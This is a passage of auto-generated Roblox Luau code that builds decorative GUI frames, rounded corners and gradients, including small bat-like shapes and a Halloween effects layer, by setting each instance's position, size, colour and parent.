G.Frame_66.Position = UDim2.new(0, 311, 0, 22)
G.Frame_66.Rotation = -90
G.Frame_66.Size = UDim2.new(0, 46, 0, 1)
G.Frame_66.ZIndex = 12
G.Frame_66.Parent = G.Frame_13

-- Frame_67 (Frame)
G.Frame_67 = Instance.new("Frame")
G.Frame_67.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_67.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_67.BackgroundTransparency = 0.62000000476837158
G.Frame_67.BorderSizePixel = 0
G.Frame_67.Position = UDim2.new(0, 297, 0, 42)
G.Frame_67.Rotation = -78.75
G.Frame_67.Size = UDim2.new(0, 5, 0, 1)
G.Frame_67.ZIndex = 12
G.Frame_67.Parent = G.Frame_13

-- Frame_68 (Frame)
G.Frame_68 = Instance.new("Frame")
G.Frame_68.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_68.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_68.BackgroundTransparency = 0.62000000476837158
G.Frame_68.BorderSizePixel = 0
G.Frame_68.Position = UDim2.new(0, 299, 0, 37)
G.Frame_68.Rotation = -56.25
G.Frame_68.Size = UDim2.new(0, 5, 0, 1)
G.Frame_68.ZIndex = 12
G.Frame_68.Parent = G.Frame_13

-- Frame_69 (Frame)
G.Frame_69 = Instance.new("Frame")
G.Frame_69.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_69.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_69.BackgroundTransparency = 0.62000000476837158
G.Frame_69.BorderSizePixel = 0
G.Frame_69.Position = UDim2.new(0, 303, 0, 33)
G.Frame_69.Rotation = -33.75
G.Frame_69.Size = UDim2.new(0, 5, 0, 1)
G.Frame_69.ZIndex = 12
G.Frame_69.Parent = G.Frame_13

-- Frame_70 (Frame)
G.Frame_70 = Instance.new("Frame")
G.Frame_70.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_70.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_70.BackgroundTransparency = 0.62000000476837158
G.Frame_70.BorderSizePixel = 0
G.Frame_70.Position = UDim2.new(0, 308, 0, 31)
G.Frame_70.Rotation = -11.25
G.Frame_70.Size = UDim2.new(0, 5, 0, 1)
G.Frame_70.ZIndex = 12
G.Frame_70.Parent = G.Frame_13

-- Frame_71 (Frame)
G.Frame_71 = Instance.new("Frame")
G.Frame_71.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_71.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_71.BackgroundTransparency = 0.62000000476837158
G.Frame_71.BorderSizePixel = 0
G.Frame_71.Position = UDim2.new(0, 284, 0, 39)
G.Frame_71.Rotation = -78.75
G.Frame_71.Size = UDim2.new(0, 11, 0, 1)
G.Frame_71.ZIndex = 12
G.Frame_71.Parent = G.Frame_13

-- Frame_72 (Frame)
G.Frame_72 = Instance.new("Frame")
G.Frame_72.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_72.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_72.BackgroundTransparency = 0.62000000476837158
G.Frame_72.BorderSizePixel = 0
G.Frame_72.Position = UDim2.new(0, 288, 0, 29)
G.Frame_72.Rotation = -56.25
G.Frame_72.Size = UDim2.new(0, 11, 0, 1)
G.Frame_72.ZIndex = 12
G.Frame_72.Parent = G.Frame_13

-- Frame_73 (Frame)
G.Frame_73 = Instance.new("Frame")
G.Frame_73.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_73.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_73.BackgroundTransparency = 0.62000000476837158
G.Frame_73.BorderSizePixel = 0
G.Frame_73.Position = UDim2.new(0, 295, 0, 22)
G.Frame_73.Rotation = -33.75
G.Frame_73.Size = UDim2.new(0, 11, 0, 1)
G.Frame_73.ZIndex = 12
G.Frame_73.Parent = G.Frame_13

-- Frame_74 (Frame)
G.Frame_74 = Instance.new("Frame")
G.Frame_74.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_74.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_74.BackgroundTransparency = 0.62000000476837158
G.Frame_74.BorderSizePixel = 0
G.Frame_74.Position = UDim2.new(0, 305, 0, 18)
G.Frame_74.Rotation = -11.25
G.Frame_74.Size = UDim2.new(0, 11, 0, 1)
G.Frame_74.ZIndex = 12
G.Frame_74.Parent = G.Frame_13

-- Frame_75 (Frame)
G.Frame_75 = Instance.new("Frame")
G.Frame_75.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_75.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_75.BackgroundTransparency = 0.62000000476837158
G.Frame_75.BorderSizePixel = 0
G.Frame_75.Position = UDim2.new(0, 271, 0, 37)
G.Frame_75.Rotation = -78.75
G.Frame_75.Size = UDim2.new(0, 16, 0, 1)
G.Frame_75.ZIndex = 12
G.Frame_75.Parent = G.Frame_13

-- Frame_76 (Frame)
G.Frame_76 = Instance.new("Frame")
G.Frame_76.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_76.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_76.BackgroundTransparency = 0.62000000476837158
G.Frame_76.BorderSizePixel = 0
G.Frame_76.Position = UDim2.new(0, 277, 0, 22)
G.Frame_76.Rotation = -56.25
G.Frame_76.Size = UDim2.new(0, 16, 0, 1)
G.Frame_76.ZIndex = 12
G.Frame_76.Parent = G.Frame_13

-- Frame_77 (Frame)
G.Frame_77 = Instance.new("Frame")
G.Frame_77.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_77.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_77.BackgroundTransparency = 0.62000000476837158
G.Frame_77.BorderSizePixel = 0
G.Frame_77.Position = UDim2.new(0, 288, 0, 11)
G.Frame_77.Rotation = -33.75
G.Frame_77.Size = UDim2.new(0, 16, 0, 1)
G.Frame_77.ZIndex = 12
G.Frame_77.Parent = G.Frame_13

-- Frame_78 (Frame)
G.Frame_78 = Instance.new("Frame")
G.Frame_78.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_78.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_78.BackgroundTransparency = 0.62000000476837158
G.Frame_78.BorderSizePixel = 0
G.Frame_78.Position = UDim2.new(0, 303, 0, 5)
G.Frame_78.Rotation = -11.25
G.Frame_78.Size = UDim2.new(0, 16, 0, 1)
G.Frame_78.ZIndex = 12
G.Frame_78.Parent = G.Frame_13

-- Frame_79 (Frame)
G.Frame_79 = Instance.new("Frame")
G.Frame_79.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_79.BorderSizePixel = 0
G.Frame_79.Position = UDim2.new(-0.23750254511833191, 0, 1, -20)
G.Frame_79.Size = UDim2.new(1.7000000476837158, 0, 0, 24)
G.Frame_79.ZIndex = 11
G.Frame_79.Parent = G.Frame_13

-- UICorner_45 (UICorner)
G.UICorner_45 = Instance.new("UICorner")
G.UICorner_45.CornerRadius = UDim.new(0, 9999)
G.UICorner_45.Parent = G.Frame_79

-- UIGradient_4 (UIGradient)
G.UIGradient_4 = Instance.new("UIGradient")
G.UIGradient_4.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0.8399999737739563, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_4.Parent = G.Frame_79

-- Frame_80 (Frame)
G.Frame_80 = Instance.new("Frame")
G.Frame_80.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_80.BackgroundTransparency = 1
G.Frame_80.Position = UDim2.new(0, 139, 0, 9)
G.Frame_80.Size = UDim2.new(0, 22, 0, 10)
G.Frame_80.ZIndex = 3
G.Frame_80.Parent = G.Frame_13

-- Frame_81 (Frame)
G.Frame_81 = Instance.new("Frame")
G.Frame_81.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_81.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_81.BorderSizePixel = 0
G.Frame_81.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_81.Size = UDim2.new(0, 4, 0, 6)
G.Frame_81.ZIndex = 2
G.Frame_81.Parent = G.Frame_80

-- UICorner_46 (UICorner)
G.UICorner_46 = Instance.new("UICorner")
G.UICorner_46.CornerRadius = UDim.new(0, 9999)
G.UICorner_46.Parent = G.Frame_81

-- Frame_82 (Frame)
G.Frame_82 = Instance.new("Frame")
G.Frame_82.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_82.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_82.BorderSizePixel = 0
G.Frame_82.Position = UDim2.new(0.5, -1, 0.55000001192092896, -2)
G.Frame_82.Rotation = -18
G.Frame_82.Size = UDim2.new(0, 1, 0, 2)
G.Frame_82.ZIndex = 2
G.Frame_82.Parent = G.Frame_80

-- Frame_83 (Frame)
G.Frame_83 = Instance.new("Frame")
G.Frame_83.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_83.BackgroundTransparency = 1
G.Frame_83.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_83.Rotation = -31.462987899780273
G.Frame_83.Size = UDim2.new(0, 21, 0, 9)
G.Frame_83.Parent = G.Frame_80

-- Frame_84 (Frame)
G.Frame_84 = Instance.new("Frame")
G.Frame_84.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_84.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_84.BorderSizePixel = 0
G.Frame_84.Position = UDim2.new(0.5, -2, 0.5, 0)
G.Frame_84.Size = UDim2.new(0, 6, 0, 5)
G.Frame_84.Parent = G.Frame_83

-- UICorner_47 (UICorner)
G.UICorner_47 = Instance.new("UICorner")
G.UICorner_47.CornerRadius = UDim.new(0, 9999)
G.UICorner_47.Parent = G.Frame_84

-- Frame_85 (Frame)
G.Frame_85 = Instance.new("Frame")
G.Frame_85.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_85.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_85.BorderSizePixel = 0
G.Frame_85.Position = UDim2.new(0.5, -6, 0.5, 0)
G.Frame_85.Size = UDim2.new(0, 5, 0, 4)
G.Frame_85.Parent = G.Frame_83

-- UICorner_48 (UICorner)
G.UICorner_48 = Instance.new("UICorner")
G.UICorner_48.CornerRadius = UDim.new(0, 9999)
G.UICorner_48.Parent = G.Frame_85

-- Frame_86 (Frame)
G.Frame_86 = Instance.new("Frame")
G.Frame_86.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_86.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_86.BorderSizePixel = 0
G.Frame_86.Position = UDim2.new(0.5, -9, 0.5, -1)
G.Frame_86.Size = UDim2.new(0, 4, 0, 3)
G.Frame_86.Parent = G.Frame_83

-- UICorner_49 (UICorner)
G.UICorner_49 = Instance.new("UICorner")
G.UICorner_49.CornerRadius = UDim.new(0, 9999)
G.UICorner_49.Parent = G.Frame_86

-- Frame_87 (Frame)
G.Frame_87 = Instance.new("Frame")
G.Frame_87.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_87.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_87.BorderSizePixel = 0
G.Frame_87.Position = UDim2.new(0, 5, 0, 2)
G.Frame_87.Rotation = -165.96376037597656
G.Frame_87.Size = UDim2.new(0, 11, 0, 1)
G.Frame_87.Parent = G.Frame_83

-- Frame_88 (Frame)
G.Frame_88 = Instance.new("Frame")
G.Frame_88.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_88.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_88.BorderSizePixel = 0
G.Frame_88.Position = UDim2.new(0.5, 1, 0.55000001192092896, -2)
G.Frame_88.Rotation = 18
G.Frame_88.Size = UDim2.new(0, 1, 0, 2)
G.Frame_88.ZIndex = 2
G.Frame_88.Parent = G.Frame_80

-- Frame_89 (Frame)
G.Frame_89 = Instance.new("Frame")
G.Frame_89.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_89.BackgroundTransparency = 1
G.Frame_89.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_89.Rotation = 31.462987899780273
G.Frame_89.Size = UDim2.new(0, 21, 0, 9)
G.Frame_89.Parent = G.Frame_80

-- Frame_90 (Frame)
G.Frame_90 = Instance.new("Frame")
G.Frame_90.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_90.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_90.BorderSizePixel = 0
G.Frame_90.Position = UDim2.new(0.5, 2, 0.5, 0)
G.Frame_90.Size = UDim2.new(0, 6, 0, 5)
G.Frame_90.Parent = G.Frame_89

-- UICorner_50 (UICorner)
G.UICorner_50 = Instance.new("UICorner")
G.UICorner_50.CornerRadius = UDim.new(0, 9999)
G.UICorner_50.Parent = G.Frame_90

-- Frame_91 (Frame)
G.Frame_91 = Instance.new("Frame")
G.Frame_91.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_91.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_91.BorderSizePixel = 0
G.Frame_91.Position = UDim2.new(0.5, 6, 0.5, 0)
G.Frame_91.Size = UDim2.new(0, 5, 0, 4)
G.Frame_91.Parent = G.Frame_89

-- UICorner_51 (UICorner)
G.UICorner_51 = Instance.new("UICorner")
G.UICorner_51.CornerRadius = UDim.new(0, 9999)
G.UICorner_51.Parent = G.Frame_91

-- Frame_92 (Frame)
G.Frame_92 = Instance.new("Frame")
G.Frame_92.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_92.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_92.BorderSizePixel = 0
G.Frame_92.Position = UDim2.new(0.5, 9, 0.5, -1)
G.Frame_92.Size = UDim2.new(0, 4, 0, 3)
G.Frame_92.Parent = G.Frame_89

-- UICorner_52 (UICorner)
G.UICorner_52 = Instance.new("UICorner")
G.UICorner_52.CornerRadius = UDim.new(0, 9999)
G.UICorner_52.Parent = G.Frame_92

-- Frame_93 (Frame)
G.Frame_93 = Instance.new("Frame")
G.Frame_93.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_93.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_93.BorderSizePixel = 0
G.Frame_93.Position = UDim2.new(0, 15, 0, 2)
G.Frame_93.Rotation = -14.036243438720703
G.Frame_93.Size = UDim2.new(0, 11, 0, 1)
G.Frame_93.Parent = G.Frame_89

-- Frame_94 (Frame)
G.Frame_94 = Instance.new("Frame")
G.Frame_94.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_94.BackgroundTransparency = 1
G.Frame_94.Position = UDim2.new(0, 130, 0, 16)
G.Frame_94.Size = UDim2.new(0, 16, 0, 7)
G.Frame_94.ZIndex = 3
G.Frame_94.Parent = G.Frame_13

-- Frame_95 (Frame)
G.Frame_95 = Instance.new("Frame")
G.Frame_95.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_95.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_95.BorderSizePixel = 0
G.Frame_95.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_95.Size = UDim2.new(0, 3, 0, 4)
G.Frame_95.ZIndex = 2
G.Frame_95.Parent = G.Frame_94

-- UICorner_53 (UICorner)
G.UICorner_53 = Instance.new("UICorner")
G.UICorner_53.CornerRadius = UDim.new(0, 9999)
G.UICorner_53.Parent = G.Frame_95

-- Frame_96 (Frame)
G.Frame_96 = Instance.new("Frame")
G.Frame_96.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_96.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_96.BorderSizePixel = 0
G.Frame_96.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_96.Rotation = -18
G.Frame_96.Size = UDim2.new(0, 1, 0, 1)
G.Frame_96.ZIndex = 2
G.Frame_96.Parent = G.Frame_94

-- Frame_97 (Frame)
G.Frame_97 = Instance.new("Frame")
G.Frame_97.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_97.BackgroundTransparency = 1
G.Frame_97.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_97.Rotation = 2.1038408279418945
G.Frame_97.Size = UDim2.new(0, 15, 0, 6)
G.Frame_97.Parent = G.Frame_94

-- Frame_98 (Frame)
G.Frame_98 = Instance.new("Frame")
G.Frame_98.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_98.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_98.BorderSizePixel = 0
G.Frame_98.Position = UDim2.new(0.5, -1, 0.5, 0)
G.Frame_98.Size = UDim2.new(0, 4, 0, 3)
G.Frame_98.Parent = G.Frame_97

-- UICorner_54 (UICorner)
G.UICorner_54 = Instance.new("UICorner")
G.UICorner_54.CornerRadius = UDim.new(0, 9999)
G.UICorner_54.Parent = G.Frame_98

-- Frame_99 (Frame)
G.Frame_99 = Instance.new("Frame")
G.Frame_99.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_99.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_99.BorderSizePixel = 0
G.Frame_99.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_99.Size = UDim2.new(0, 3, 0, 3)
G.Frame_99.Parent = G.Frame_97

-- UICorner_55 (UICorner)
G.UICorner_55 = Instance.new("UICorner")
G.UICorner_55.CornerRadius = UDim.new(0, 9999)
G.UICorner_55.Parent = G.Frame_99

-- Frame_100 (Frame)
G.Frame_100 = Instance.new("Frame")
G.Frame_100.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_100.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_100.BorderSizePixel = 0
G.Frame_100.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_100.Size = UDim2.new(0, 3, 0, 2)
G.Frame_100.Parent = G.Frame_97

-- UICorner_56 (UICorner)
G.UICorner_56 = Instance.new("UICorner")
G.UICorner_56.CornerRadius = UDim.new(0, 9999)
G.UICorner_56.Parent = G.Frame_100

-- Frame_101 (Frame)
G.Frame_101 = Instance.new("Frame")
G.Frame_101.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_101.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_101.BorderSizePixel = 0
G.Frame_101.Position = UDim2.new(0, 3, 0, 1)
G.Frame_101.Rotation = -165.96376037597656
G.Frame_101.Size = UDim2.new(0, 8, 0, 0)
G.Frame_101.Parent = G.Frame_97

-- Frame_102 (Frame)
G.Frame_102 = Instance.new("Frame")
G.Frame_102.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_102.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_102.BorderSizePixel = 0
G.Frame_102.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_102.Rotation = 18
G.Frame_102.Size = UDim2.new(0, 1, 0, 1)
G.Frame_102.ZIndex = 2
G.Frame_102.Parent = G.Frame_94

-- Frame_103 (Frame)
G.Frame_103 = Instance.new("Frame")
G.Frame_103.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_103.BackgroundTransparency = 1
G.Frame_103.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_103.Rotation = -2.1038408279418945
G.Frame_103.Size = UDim2.new(0, 15, 0, 6)
G.Frame_103.Parent = G.Frame_94

-- Frame_104 (Frame)
G.Frame_104 = Instance.new("Frame")
G.Frame_104.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_104.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_104.BorderSizePixel = 0
G.Frame_104.Position = UDim2.new(0.5, 1, 0.5, 0)
G.Frame_104.Size = UDim2.new(0, 4, 0, 3)
G.Frame_104.Parent = G.Frame_103

-- UICorner_57 (UICorner)
G.UICorner_57 = Instance.new("UICorner")
G.UICorner_57.CornerRadius = UDim.new(0, 9999)
G.UICorner_57.Parent = G.Frame_104

-- Frame_105 (Frame)
G.Frame_105 = Instance.new("Frame")
G.Frame_105.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_105.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_105.BorderSizePixel = 0
G.Frame_105.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_105.Size = UDim2.new(0, 3, 0, 3)
G.Frame_105.Parent = G.Frame_103

-- UICorner_58 (UICorner)
G.UICorner_58 = Instance.new("UICorner")
G.UICorner_58.CornerRadius = UDim.new(0, 9999)
G.UICorner_58.Parent = G.Frame_105

-- Frame_106 (Frame)
G.Frame_106 = Instance.new("Frame")
G.Frame_106.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_106.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_106.BorderSizePixel = 0
G.Frame_106.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_106.Size = UDim2.new(0, 3, 0, 2)
G.Frame_106.Parent = G.Frame_103

-- UICorner_59 (UICorner)
G.UICorner_59 = Instance.new("UICorner")
G.UICorner_59.CornerRadius = UDim.new(0, 9999)
G.UICorner_59.Parent = G.Frame_106

-- Frame_107 (Frame)
G.Frame_107 = Instance.new("Frame")
G.Frame_107.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_107.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_107.BorderSizePixel = 0
G.Frame_107.Position = UDim2.new(0, 11, 0, 1)
G.Frame_107.Rotation = -14.036243438720703
G.Frame_107.Size = UDim2.new(0, 8, 0, 0)
G.Frame_107.Parent = G.Frame_103

-- Frame_108 (Frame)
G.Frame_108 = Instance.new("Frame")
G.Frame_108.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_108.BackgroundTransparency = 1
G.Frame_108.Size = UDim2.new(0, 40, 0, 46)
G.Frame_108.Visible = false
G.Frame_108.ZIndex = 7
G.Frame_108.Parent = G.Frame_13

-- UIScale_6 (UIScale)
G.UIScale_6 = Instance.new("UIScale")
G.UIScale_6.Parent = G.Frame_108

-- Frame_109 (Frame)
G.Frame_109 = Instance.new("Frame")
G.Frame_109.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_109.BackgroundTransparency = 0.86000001430511475
G.Frame_109.BorderSizePixel = 0
G.Frame_109.Position = UDim2.new(0, 2, 0, 3)
G.Frame_109.Size = UDim2.new(0, 36, 0, 36)
G.Frame_109.Parent = G.Frame_108

-- UICorner_60 (UICorner)
G.UICorner_60 = Instance.new("UICorner")
G.UICorner_60.CornerRadius = UDim.new(0, 9999)
G.UICorner_60.Parent = G.Frame_109

-- Frame_110 (Frame)
G.Frame_110 = Instance.new("Frame")
G.Frame_110.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_110.BackgroundTransparency = 0.11999999731779099
G.Frame_110.BorderSizePixel = 0
G.Frame_110.Position = UDim2.new(0, 9, 0, 7)
G.Frame_110.Size = UDim2.new(0, 22, 0, 26)
G.Frame_110.ZIndex = 2
G.Frame_110.Parent = G.Frame_108

-- UICorner_61 (UICorner)
G.UICorner_61 = Instance.new("UICorner")
G.UICorner_61.CornerRadius = UDim.new(0, 11)
G.UICorner_61.Parent = G.Frame_110

-- Frame_111 (Frame)
G.Frame_111 = Instance.new("Frame")
G.Frame_111.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_111.BackgroundTransparency = 0.11999999731779099
G.Frame_111.BorderSizePixel = 0
G.Frame_111.Position = UDim2.new(0, 9, 0, 28)
G.Frame_111.Size = UDim2.new(0, 6, 0, 7)
G.Frame_111.ZIndex = 2
G.Frame_111.Parent = G.Frame_108

-- UICorner_62 (UICorner)
G.UICorner_62 = Instance.new("UICorner")
G.UICorner_62.CornerRadius = UDim.new(0, 9999)
G.UICorner_62.Parent = G.Frame_111

-- Frame_112 (Frame)
G.Frame_112 = Instance.new("Frame")
G.Frame_112.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_112.BackgroundTransparency = 0.11999999731779099
G.Frame_112.BorderSizePixel = 0
G.Frame_112.Position = UDim2.new(0, 14, 0, 28)
G.Frame_112.Size = UDim2.new(0, 6, 0, 7)
G.Frame_112.ZIndex = 2
G.Frame_112.Parent = G.Frame_108

-- UICorner_63 (UICorner)
G.UICorner_63 = Instance.new("UICorner")
G.UICorner_63.CornerRadius = UDim.new(0, 9999)
G.UICorner_63.Parent = G.Frame_112

-- Frame_113 (Frame)
G.Frame_113 = Instance.new("Frame")
G.Frame_113.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_113.BackgroundTransparency = 0.11999999731779099
G.Frame_113.BorderSizePixel = 0
G.Frame_113.Position = UDim2.new(0, 19, 0, 28)
G.Frame_113.Size = UDim2.new(0, 6, 0, 7)
G.Frame_113.ZIndex = 2
G.Frame_113.Parent = G.Frame_108

-- UICorner_64 (UICorner)
G.UICorner_64 = Instance.new("UICorner")
G.UICorner_64.CornerRadius = UDim.new(0, 9999)
G.UICorner_64.Parent = G.Frame_113

-- Frame_114 (Frame)
G.Frame_114 = Instance.new("Frame")
G.Frame_114.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_114.BackgroundTransparency = 0.11999999731779099
G.Frame_114.BorderSizePixel = 0
G.Frame_114.Position = UDim2.new(0, 24, 0, 28)
G.Frame_114.Size = UDim2.new(0, 6, 0, 7)
G.Frame_114.ZIndex = 2
G.Frame_114.Parent = G.Frame_108

-- UICorner_65 (UICorner)
G.UICorner_65 = Instance.new("UICorner")
G.UICorner_65.CornerRadius = UDim.new(0, 9999)
G.UICorner_65.Parent = G.Frame_114

-- Frame_115 (Frame)
G.Frame_115 = Instance.new("Frame")
G.Frame_115.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_115.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_115.BackgroundTransparency = 0.11999999731779099
G.Frame_115.BorderSizePixel = 0
G.Frame_115.Position = UDim2.new(0, 8, 0, 20)
G.Frame_115.Size = UDim2.new(0, 8, 0, 4)
G.Frame_115.ZIndex = 2
G.Frame_115.Parent = G.Frame_108

-- UICorner_66 (UICorner)
G.UICorner_66 = Instance.new("UICorner")
G.UICorner_66.CornerRadius = UDim.new(0, 9999)
G.UICorner_66.Parent = G.Frame_115

-- Frame_116 (Frame)
G.Frame_116 = Instance.new("Frame")
G.Frame_116.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_116.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_116.BackgroundTransparency = 0.11999999731779099
G.Frame_116.BorderSizePixel = 0
G.Frame_116.Position = UDim2.new(0, 32, 0, 20)
G.Frame_116.Size = UDim2.new(0, 8, 0, 4)
G.Frame_116.ZIndex = 2
G.Frame_116.Parent = G.Frame_108

-- UICorner_67 (UICorner)
G.UICorner_67 = Instance.new("UICorner")
G.UICorner_67.CornerRadius = UDim.new(0, 9999)
G.UICorner_67.Parent = G.Frame_116

-- Frame_117 (Frame)
G.Frame_117 = Instance.new("Frame")
G.Frame_117.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_117.BorderSizePixel = 0
G.Frame_117.Position = UDim2.new(0, 14, 0, 13)
G.Frame_117.Size = UDim2.new(0, 4, 0, 6)
G.Frame_117.ZIndex = 3
G.Frame_117.Parent = G.Frame_108

-- UICorner_68 (UICorner)
G.UICorner_68 = Instance.new("UICorner")
G.UICorner_68.CornerRadius = UDim.new(0, 9999)
G.UICorner_68.Parent = G.Frame_117

-- Frame_118 (Frame)
G.Frame_118 = Instance.new("Frame")
G.Frame_118.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_118.BorderSizePixel = 0
G.Frame_118.Position = UDim2.new(0, 22, 0, 13)
G.Frame_118.Size = UDim2.new(0, 4, 0, 6)
G.Frame_118.ZIndex = 3
G.Frame_118.Parent = G.Frame_108

-- UICorner_69 (UICorner)
G.UICorner_69 = Instance.new("UICorner")
G.UICorner_69.CornerRadius = UDim.new(0, 9999)
G.UICorner_69.Parent = G.Frame_118

-- Frame_119 (Frame)
G.Frame_119 = Instance.new("Frame")
G.Frame_119.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_119.BorderSizePixel = 0
G.Frame_119.Position = UDim2.new(0, 18, 0, 22)
G.Frame_119.Size = UDim2.new(0, 4, 0, 4)
G.Frame_119.ZIndex = 3
G.Frame_119.Parent = G.Frame_108

-- UICorner_70 (UICorner)
G.UICorner_70 = Instance.new("UICorner")
G.UICorner_70.CornerRadius = UDim.new(0, 9999)
G.UICorner_70.Parent = G.Frame_119

-- HalloweenFx (Frame)
G.HalloweenFx = Instance.new("Frame")
G.HalloweenFx.Name = "HalloweenFx"
G.HalloweenFx.BackgroundTransparency = 1
G.HalloweenFx.Size = UDim2.new(1, 0, 1, 0)
G.HalloweenFx.ZIndex = 5
G.HalloweenFx.Parent = G.Main

-- Frame_120 (Frame)
G.Frame_120 = Instance.new("Frame")
G.Frame_120.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_120.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_120.BackgroundTransparency = 0.94866728782653809
G.Frame_120.BorderSizePixel = 0
G.Frame_120.Position = UDim2.new(0.63130134344100952, 0, 0.073332466185092926, 0)
G.Frame_120.Size = UDim2.new(0, 2, 0, 2)
G.Frame_120.Parent = G.HalloweenFx

-- UICorner_71 (UICorner)
G.UICorner_71 = Instance.new("UICorner")
G.UICorner_71.CornerRadius = UDim.new(0, 9999)
